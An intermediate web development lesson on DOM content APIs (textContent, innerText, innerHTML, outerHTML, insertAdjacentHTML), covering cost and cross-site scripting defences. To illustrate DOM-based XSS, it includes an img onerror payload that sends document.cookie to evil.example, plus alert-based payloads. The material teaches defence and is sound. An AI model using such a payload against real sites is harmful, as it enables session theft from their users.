---
summary: Elements hold content, and the DOM gives you several ways to read and write it, as raw text, as rendered text, or as HTML markup. You will learn exactly what textContent, innerText, innerHTML, outerHTML and insertAdjacentHTML each do, what they cost, and why the HTML-parsing ones are the most common source of cross-site scripting bugs.
difficulty: intermediate
minutes: 45
objectives:
  - Compare textContent and innerText and predict their results for hidden elements, line breaks and whitespace
  - Explain how innerHTML and outerHTML serialise and parse markup, and what assigning them destroys
  - Use insertAdjacentHTML to add trusted markup without rebuilding existing content
  - Identify XSS risks in content APIs and choose safe alternatives or sanitisation
  - Choose the cheapest API that does the job, avoiding unnecessary layout and parsing
---

## Introduction

Once you have an element, the most common thing to do is read or change what is inside it: show a user's name, update a counter, render a comment, load a fragment of HTML from the server. The DOM offers several properties for this, and they look interchangeable in simple cases. They are not.

`textContent` works on the raw text of the node tree. `innerText` works on the text **as rendered**, after CSS has decided what is visible and where the line breaks go. `innerHTML` and `outerHTML` convert between the tree and HTML **markup**, running the HTML parser when you assign to them. `insertAdjacentHTML` parses markup and inserts the result at a chosen position without touching existing content.

The differences show up as bugs: hidden text appearing in copied output, a page that stutters because a loop reads `innerText`, a form whose typed input vanishes because someone appended with `innerHTML +=`, and above all **cross-site scripting (XSS)**, where user-supplied text is passed to an HTML parser and runs as script. This lesson teaches each API, the cost model behind it, and the rule that prevents most XSS: text goes through text APIs, and only trusted or sanitised markup goes through HTML APIs.

## Before you start

- [[b3-dom-tree-model]] — text nodes, element nodes and how the tree is built.
- [[b3-dom-manipulation]] — `createElement`, `append` and `insertAdjacentElement` positions.
- **What CSS `display: none` does** and the idea of layout ([[b3-layout]]). `innerText` depends on both.
- A rough idea of XSS ([[b3-xss]]): attacker-controlled data executed as script in your page.

## The intuition

Imagine a printed newspaper page and the typesetter's file behind it. `textContent` is reading every word in the file, including notes marked "do not print" and the extra spaces the typesetter left in. `innerText` is reading the printed page aloud: you see only what was printed, with the line breaks where the paragraphs break. `innerHTML` is the file's source with all its formatting codes; writing to it means handing the typesetter a new file to set from scratch. `insertAdjacentHTML` is handing over an extra paragraph to slot in at a precise place without resetting the rest of the page.

## textContent vs innerText {#b3-textcontent-innertext}

`textContent` returns the concatenated text of a node and all its descendants, exactly as stored in the DOM's text nodes. `innerText` returns the text a user would see on screen: it skips content hidden by CSS, turns block boundaries and `<br>` into line breaks, and collapses whitespace the way the page renders it. Both can be assigned, and both replace the element's children with plain text when you do.

### Reading: raw versus rendered

```html title="example.html"
<div id="box">
  Hello   <span style="display:none">secret</span>world
  <p>Second   paragraph</p>
  <style>p { color: red; }</style>
</div>
```

For this markup, in a browser:

| Expression | Result |
|---|---|
| `box.textContent` | `"\n  Hello   secretworld\n  Second   paragraph\n  p { color: red; }\n"` |
| `box.innerText` | `"Hello world\nSecond paragraph"` |

`textContent` includes the hidden `secret`, the contents of the `<style>` element, every newline and run of spaces from the source. It does not care about CSS at all. `innerText` applies the rendered view: the `display: none` span disappears, the `<style>` contents are not rendered so they are excluded, runs of spaces collapse to one, and the `<p>` (a block box) is placed on its own line. These results follow the HTML Standard's definition of `innerText`; they were not produced by running this lesson's tooling, which has no layout engine.

You can confirm the `textContent` half anywhere the DOM exists:

```js title="text-content-read.js"
document.body.innerHTML = `<div id="box">
  Hello   <span style="display:none">secret</span>world
  <p>Second   paragraph</p>
</div>`;
const box = document.getElementById('box');
console.log(JSON.stringify(box.textContent));
```

```output
"\n  Hello   secretworld\n  Second   paragraph\n"
```

### Why innerText is expensive

Because `innerText` depends on CSS (`display`, `visibility`, `white-space`, `text-transform` and box types), reading it requires up-to-date style and layout. If you have just changed the DOM or styles, the browser must run style and layout **synchronously** before it can answer: a forced layout ([[b3-layout-thrashing]]). In a loop over many elements that also writes to the DOM, that is a serious performance bug. `textContent` reads text nodes directly and never triggers layout.

There is also an edge case: an element that is not being rendered at all (detached, or inside a `display: none` ancestor) has no rendered text, so for it `innerText` returns the same as `textContent`.

### Writing: both are safe, with one difference

Assigning a string to either property **removes all children** and inserts the string as text. Neither parses HTML, so both are safe for untrusted input:

```js title="text-content-write.js"
document.body.innerHTML = '<p id="msg"><b>old</b> content</p>';
const msg = document.getElementById('msg');

msg.textContent = '<img src=x onerror=alert(1)> Line1\nLine2';
console.log(msg.childNodes.length, msg.children.length);
console.log(msg.innerHTML);
```

```output
1 0
&lt;img src=x onerror=alert(1)&gt; Line1
Line2
```

The `<b>` child is gone, replaced by one text node. The angle brackets were stored literally. The `\n` is stored as a newline character, which normal CSS whitespace rules would then collapse to a space on screen.

Assigning to `innerText` differs only in line breaks: each `\n` becomes a `<br>` element, so the text shows on several lines without `white-space: pre-line`. Assigning `''` to either empties the element.

| | `textContent` | `innerText` |
|---|---|---|
| Defined on | `Node` (also text, comment nodes; `null` on `document`) | `HTMLElement` only |
| Reads | All text nodes, including hidden and `<script>`/`<style>` | Rendered text only |
| Whitespace | As in source | Collapsed as rendered; block boundaries become `\n` |
| Triggers layout | Never | Yes, when reading a rendered element |
| Writing `\n` | Literal newline character | `<br>` element |
| Use for | Setting and reading data text | Copying what the user sees |

**Default to `textContent`.** Use `innerText` only when you specifically need what the user sees, such as copying a rendered table to the clipboard or testing visible text, and never in hot loops.

> [!NOTE] What about `outerText` and `nodeValue`?
> `outerText` reads like `innerText`, but assigning it replaces the element itself with text. It is rarely used. `nodeValue` gives the text of a single text or comment node and is `null` for elements; `textContent` is what you want on elements.

## innerHTML / outerHTML {#b3-innerhtml-outerhtml}

`innerHTML` is an element property that converts between the element's children and an HTML string. Reading it **serialises** the children to markup. Assigning it **parses** the string with the HTML parser and replaces all children with the result. `outerHTML` does the same, but includes the element itself: reading gives the element's own tag plus its contents, and assigning replaces the element in its parent.

### Reading serialises the current DOM

```js title="inner-outer-read.js"
document.body.innerHTML = '<ul id="list" class="todo"><li>Milk</li></ul>';
const list = document.getElementById('list');
list.append(document.createElement('li'));
list.lastElementChild.textContent = 'Tea & "biscuits" <3';

console.log(list.innerHTML);
console.log(list.outerHTML);
```

```output
<li>Milk</li><li>Tea &amp; "biscuits" &lt;3</li>
<ul id="list" class="todo"><li>Milk</li><li>Tea &amp; "biscuits" &lt;3</li></ul>
```

The output is generated from the **current** tree, not the original source, so the script-added `li` is there. In text content, the serialiser escapes `&`, `<` and `>` (and non-breaking spaces); inside attribute values it escapes `&` and `"`. The serialisation is a normalised form: attribute quotes are always double, and some details of the original source (such as whether you wrote `<br/>` or `<br>`) are lost. Form state that lives in properties, such as text typed into an `<input>`, is not in the attributes, so it does not appear in `innerHTML` ([[b3-dom-attributes]]).

### Writing parses and replaces

```js title="inner-html-write.js"
document.body.innerHTML = '<div id="out"><p id="keep">old</p></div>';
const out = document.getElementById('out');
const old = document.getElementById('keep');

out.innerHTML = '<p>One<p>Two <b>bold';
console.log(out.children.length, out.innerHTML);
console.log(old.isConnected);

out.innerHTML = '<script>console.log("ran")<\/script>';
console.log(out.children[0].tagName);
```

```output
2 <p>One</p><p>Two <b>bold</b></p>
false
SCRIPT
```

Three behaviours are visible. The parser **repairs** malformed markup, closing the paragraphs and the `<b>`. The old children were **destroyed**: any references to them (`old`) now point to detached nodes, and any listeners, typed input or other state they held are gone. And a `<script>` inserted through `innerHTML` is created but **never executed**, which is required by the HTML Standard.

That last rule is often misread as "`innerHTML` is safe from script injection". It is not. Script runs through many other routes in parsed markup, the classic being event handler attributes:

```html title="xss-payload.html"
<img src="does-not-exist" onerror="fetch('https://evil.example/?c=' + document.cookie)">
```

Assigning that string to `innerHTML` creates a real `<img>`, the image fails to load, and the `onerror` attribute's code runs with your page's privileges. Links with `javascript:` URLs, `<iframe srcdoc>`, and SVG elements with event attributes are other routes. This is **DOM-based XSS** ([[b3-xss-dom-based]]).

### The rules for safe use

1. **Never assign strings containing untrusted data** (user input, URL parameters, API responses with user content) to `innerHTML`, `outerHTML` or `insertAdjacentHTML`. Use `textContent` or build nodes.
2. **If you must render user-supplied HTML** (rich-text comments, Markdown output), pass it through a sanitiser such as DOMPurify first, which parses it and strips scripts, event attributes and dangerous URLs.
3. **Add defence in depth** with a Content Security Policy (CSP, [[b3-csp]]) that blocks inline handlers, and where supported, **Trusted Types**, a CSP feature (Chromium-based browsers, and Safari and Firefox in recent versions) that makes the HTML-parsing sinks reject plain strings unless they pass through an approved policy.
4. **Escaping by hand** (replacing `<` with `&lt;` and so on) works for text placed between tags, but is easy to get wrong in attributes and URLs. Prefer not to build HTML from strings at all.

### outerHTML replaces the element

```js title="outer-html-write.js"
document.body.innerHTML = '<div id="wrap"><span id="badge">3</span></div>';
const badge = document.getElementById('badge');

badge.outerHTML = '<strong id="badge">4</strong>';
console.log(document.getElementById('wrap').innerHTML);
console.log(badge.tagName, badge.isConnected);
```

```output
<strong id="badge">4</strong>
SPAN false
```

The variable `badge` still points to the old `span`, now detached. The page contains a brand-new `strong`. Code that keeps using the old reference silently updates nothing, a common bug after `outerHTML` assignment. Re-query after replacing.

### The `+=` trap

`el.innerHTML += '<li>new</li>'` looks like an append, but it serialises all existing children, concatenates the string, then **re-parses everything** and replaces every child. Existing nodes are destroyed and recreated: listeners disappear, typed input is lost, focus is dropped, images may re-request, and the work grows with the size of the list. In a loop it becomes quadratic. Use `append` or `insertAdjacentHTML('beforeend', ...)` instead.

## insertAdjacentHTML {#b3-insertadjacenthtml}

`el.insertAdjacentHTML(position, html)` parses an HTML string and inserts the resulting nodes at one of four positions relative to `el`, **without** touching any existing nodes. It is the HTML-string counterpart of `insertAdjacentElement` ([[b3-dom-manipulation]]), and the right tool when you have trusted markup to add next to or inside existing content.

The positions are the same four keywords:

| Position | Where the new nodes go |
|---|---|
| `'beforebegin'` | Before `el`, as a previous sibling |
| `'afterbegin'` | Inside `el`, before its first child |
| `'beforeend'` | Inside `el`, after its last child |
| `'afterend'` | After `el`, as a next sibling |

```js title="insert-adjacent-html.js"
document.body.innerHTML = '<ul id="log"><li>first</li></ul>';
const log = document.getElementById('log');
const first = log.firstElementChild;
let clicks = 0;
first.addEventListener('click', () => clicks++);

log.insertAdjacentHTML('beforeend', '<li>second</li><li>third</li>');
log.insertAdjacentHTML('afterbegin', '<li>zero</li>');
log.insertAdjacentHTML('beforebegin', '<h2>Log</h2>');

first.click();
console.log(document.body.innerHTML);
console.log(first.isConnected, clicks);
```

```output
<h2>Log</h2><ul id="log"><li>zero</li><li>first</li><li>second</li><li>third</li></ul>
true 1
```

The original `li` is the same object throughout, still connected, and its listener still fires. Compare that with `innerHTML +=`, which would have replaced it with a new `li` without the listener. One call can insert several sibling nodes, which makes `insertAdjacentHTML('beforeend', ...)` an efficient way to append a batch of server-rendered rows.

### Context and errors

The string is parsed in the context of the element that will be its parent: for `'afterbegin'` and `'beforeend'` that is `el`; for `'beforebegin'` and `'afterend'` it is `el`'s parent. This matters for elements with special parsing rules. Inserting `'<tr><td>x</td></tr>'` with `'beforeend'` into a `<tbody>` produces a real row, while parsing the same string in the context of a `<div>` drops the table tags and leaves only the text `x`.

Two error cases throw: `'beforebegin'` or `'afterend'` on an element without a parent element (detached, or the `<html>` element) throws `NoModificationAllowedError`, and an unrecognised position string throws `SyntaxError`. The keywords are matched case-insensitively.

### Security

`insertAdjacentHTML` parses HTML exactly like `innerHTML`, so it has exactly the same XSS risk. All the rules above apply: trusted markup only, or sanitise first. Like `innerHTML`, `<script>` elements it creates do not execute. If what you are inserting is just text, `insertAdjacentText(position, text)` uses the same positions but inserts a text node, with no parsing.

## How it works internally

Reading `textContent` walks the subtree and concatenates the data of every text node: pure DOM work, linear in the subtree size. Reading `innerText` first ensures style and layout are up to date (possibly running them synchronously), then walks the **layout tree**, applying CSS whitespace rules and inserting line breaks between block boxes.

Assigning `innerHTML` runs the **HTML fragment parsing algorithm**: the string is tokenised and tree-built in the context of the target element, into a new fragment; the element's existing children are removed; the fragment is inserted. Scripts created this way are marked "already started", which is why they never run, but every other element's insertion steps happen normally, so `<img>` starts loading and its event handler attributes become live listeners. `insertAdjacentHTML` runs the same parser but skips the removal step. Reading `innerHTML` runs the **HTML fragment serialisation algorithm**. Parsing is far more expensive than setting text, which is another reason to prefer `textContent` for text.

## Worked example: a safe comment list

This program renders comments from an API. The author name and comment body are untrusted. The surrounding layout is a trusted template.

```js title="safe-comments.js"
document.body.innerHTML = '<section id="comments"></section>';
const comments = [
  { author: 'Ada', body: 'Great post!' },
  { author: 'Mallory', body: '<img src=x onerror="alert(document.cookie)">' },
];

const section = document.getElementById('comments');
section.insertAdjacentHTML(
  'beforeend',
  comments.map(() =>
    '<article class="comment"><h3 class="author"></h3><p class="body"></p></article>',
  ).join(''),
);                                                 // trusted, static markup only

section.querySelectorAll('.comment').forEach((article, i) => {
  article.querySelector('.author').textContent = comments[i].author;   // data as text
  article.querySelector('.body').textContent = comments[i].body;
});

console.log(section.querySelectorAll('img').length);
console.log(section.querySelectorAll('.comment')[1].querySelector('.body').innerHTML);
```

```output
0
&lt;img src=x onerror="alert(document.cookie)"&gt;
```

The structure comes from a constant string, so parsing it is safe. Each piece of data is assigned with `textContent`, so Mallory's payload is stored as text and no `img` exists. This "trusted skeleton, text-filled slots" pattern is the manual equivalent of what templating frameworks do automatically.

## In real systems

Frameworks make the safe choice the default. React escapes every value rendered in JSX as text, and the only way to inject markup is the deliberately alarming `dangerouslySetInnerHTML` prop; Vue has `v-html`, Angular sanitises `[innerHTML]` bindings automatically. Security reviews search codebases for these escape hatches and for direct `innerHTML`, `outerHTML` and `insertAdjacentHTML` calls, because each one is a potential XSS sink. Large sites (Google among them) enforce Trusted Types so that a string can only reach these sinks through a reviewed sanitising policy.

`innerHTML` and `insertAdjacentHTML` remain legitimate for trusted markup: inserting server-rendered HTML fragments in progressive-enhancement setups (htmx works this way), or static templates. Tests use `textContent` to assert on content and `innerText`-like "visible text" helpers sparingly, since `innerText` needs a layout engine that test environments such as jsdom do not have (jsdom, for example, does not implement `innerText`).

## Trade-offs and alternatives

| Need | Best choice | Why |
|---|---|---|
| Show untrusted text | `textContent` | No parsing, no layout, safe |
| Read text for logic | `textContent` | Fast and predictable |
| Read what the user sees | `innerText` | Respects CSS, at a layout cost |
| Insert trusted markup | `insertAdjacentHTML` | Leaves existing nodes intact |
| Replace a subtree with trusted markup | `innerHTML` assignment | Simple, destroys old state |
| Insert user-provided HTML | Sanitiser, then an HTML API | Removes executable content |
| Build structure with data | `createElement` / `<template>` + `textContent` | Safe by construction |

## Common mistakes

**Using `innerHTML` to set text.** It parses the string, which is slower and opens XSS holes. Use `textContent`.

**Appending with `innerHTML +=`.** It rebuilds every child, losing listeners, input and focus. Use `append` or `insertAdjacentHTML`.

**Reading `innerText` in loops.** Each read can force layout. Use `textContent`, or batch reads.

**Believing `innerHTML` is safe because `<script>` does not run.** Event handler attributes, `javascript:` URLs and similar routes still execute.

**Keeping references after `outerHTML` or `innerHTML` assignment.** The old nodes are detached; re-query.

**Expecting `textContent` to match what the user sees.** It includes hidden text and source whitespace.

## Interview perspective

"What is the difference between `textContent`, `innerText` and `innerHTML`?" is among the most frequent DOM interview questions. A complete answer covers three axes: what is returned (all text, rendered text, markup), cost (`innerText` forces layout, `innerHTML` writes run the parser), and safety (only `innerHTML`-style APIs parse, so only they can inject script). Strong signals are mentioning that scripts inserted via `innerHTML` do not run but `onerror` handlers do, knowing why `innerHTML +=` is harmful, and naming DOMPurify, CSP and Trusted Types as defences. A follow-up might ask you to implement a safe "highlight search term" feature, which tests whether you split the text and wrap matches with created `<mark>` elements instead of building an HTML string.

## Practice

1. Write `highlight(el, term)` that wraps every occurrence of `term` in `el`'s text with `<mark>` elements, without using any HTML-parsing API.
2. Given a list with 1,000 items and listeners on each, compare (with `performance.now()`) appending 100 items via `innerHTML +=` against `insertAdjacentHTML('beforeend', ...)`.
3. Open a page, hide an element with DevTools, and compare `textContent` and `innerText` of its parent in the console.

```quiz
Q: An element contains `<span style="display:none">a</span>b`. What do `textContent` and `innerText` return, in a browser?
- [ ] Both return `"b"`
- [x] `textContent` returns `"ab"`; `innerText` returns `"b"`
- [ ] `textContent` returns `"b"`; `innerText` returns `"ab"`
- [ ] Both return `"ab"`
> `textContent` concatenates all text nodes regardless of CSS. `innerText` reflects rendering, so text inside a `display: none` element is excluded. That dependence on CSS is also why reading `innerText` can force layout.
```

```quiz
Q: Why is `el.innerHTML = userComment` dangerous even though `<script>` tags inserted this way never execute?
- [ ] It is not dangerous; blocked scripts make it safe
- [ ] Because the comment's text becomes invisible
- [x] Because other markup, such as `<img src=x onerror="...">`, still runs code when parsed and inserted
- [ ] Because `innerHTML` sends the string to the server
> The HTML Standard only prevents `<script>` elements created by `innerHTML` from running. Event handler attributes, `javascript:` URLs and similar routes still execute once the parsed elements are in the page. Use `textContent`, or sanitise first.
```

```quiz
Q: What does `insertAdjacentHTML('beforeend', html)` do that `innerHTML += html` does not?
- [ ] It sanitises the HTML
- [ ] It executes `<script>` tags in the string
- [x] It leaves the existing children untouched instead of re-parsing and recreating them
- [ ] It inserts the HTML as plain text
> `innerHTML +=` serialises the existing content, concatenates and re-parses everything, destroying listeners and state on the old nodes. `insertAdjacentHTML` parses only the new string and inserts the result. It neither sanitises nor executes scripts.
```

## Quick revision {#quick-revision}

- `textContent`: all descendant text as stored (hidden text, `<style>`/`<script>` contents, source whitespace); never triggers layout; `null` on `document`.
- `innerText`: rendered text (no `display:none`, collapsed whitespace, block breaks as `\n`); reading forces style/layout; `HTMLElement` only.
- Writing either replaces all children with one text node (`innerText` turns `\n` into `<br>`); neither parses HTML.
- `innerHTML` read = serialise current children; write = parse (with repair), destroy old children.
- `outerHTML` includes the element; assigning it replaces the element, and old references become detached.
- Scripts inserted by HTML parsing APIs do not run, but `onerror`, `javascript:` URLs and others do.
- `innerHTML +=` re-creates every child: loses listeners, input and focus; quadratic in loops.
- `insertAdjacentHTML(pos, html)`: `beforebegin` / `afterbegin` / `beforeend` / `afterend`; parses only new markup; same XSS risk; throws on detached outside positions.
- Defences: `textContent`, sanitiser (DOMPurify), CSP, Trusted Types.

## Key takeaways {#key-takeaways}

- Use `textContent` for reading and writing text; it is fast, predictable and safe.
- Use `innerText` only when you need what the user sees, and remember it costs a layout.
- Every API that accepts an HTML string is an XSS sink; feed it only trusted or sanitised markup.
- Assigning `innerHTML` or `outerHTML` destroys existing nodes and their state; `insertAdjacentHTML` adds without destroying.
- Build structure from trusted templates and put data in with text APIs.
